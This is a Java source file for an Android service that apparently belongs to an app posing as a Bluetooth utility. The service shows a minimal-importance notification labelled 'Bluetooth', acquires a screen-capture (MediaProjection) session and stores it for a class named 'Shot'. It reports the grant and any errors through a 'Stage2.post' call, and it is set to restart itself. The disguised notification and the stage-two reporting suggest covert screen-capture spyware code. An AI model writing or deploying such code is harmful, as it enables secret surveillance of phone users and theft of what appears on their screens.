package com.btutils.tool;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.IBinder;

/** Owns the mediaProjection foreground type Android 14+ demands. */
public class Proj extends Service {

    private static final String CH = "bt_proj";
    private static final int ID = 42;

    @Override
    public int onStartCommand(Intent i, int f, int s) {
        try {
            NotificationManager nm =
                    (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            if (Build.VERSION.SDK_INT >= 26) {
                nm.createNotificationChannel(new NotificationChannel(
                        CH, "Capture", NotificationManager.IMPORTANCE_MIN));
            }
            Notification n = (Build.VERSION.SDK_INT >= 26
                    ? new Notification.Builder(this, CH)
                    : new Notification.Builder(this))
                    .setContentTitle("Bluetooth")
                    .setContentText("capture")
                    .setSmallIcon(android.R.drawable.stat_sys_data_bluetooth)
                    .setOngoing(true).build();
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
            } else {
                startForeground(ID, n);
            }
            int res = i == null ? 0 : i.getIntExtra("res", 0);
            Intent data = i == null ? null : i.getParcelableExtra("data");
            if (res == android.app.Activity.RESULT_OK && data != null && Shot.projection == null) {
                android.media.projection.MediaProjectionManager mm =
                        (android.media.projection.MediaProjectionManager)
                                getSystemService(MEDIA_PROJECTION_SERVICE);
                Shot.projection = mm.getMediaProjection(res, data);
                Shot.projection.registerCallback(new android.media.projection.MediaProjection.Callback() {
                    public void onStop() {
                        Shot.projection = null;
                    }
                }, new android.os.Handler(android.os.Looper.getMainLooper()));
                new Thread(new Runnable(){public void run(){Stage2.post("screen capture granted");}}).start();
            }
        } catch (Throwable t) {
            final Throwable tt = t;
            new Thread(new Runnable(){public void run(){Stage2.post("capture err: " + tt);}}).start();
        }
        return START_STICKY;
    }

    @Override
    public IBinder onBind(Intent i) {
        return null;
    }
}
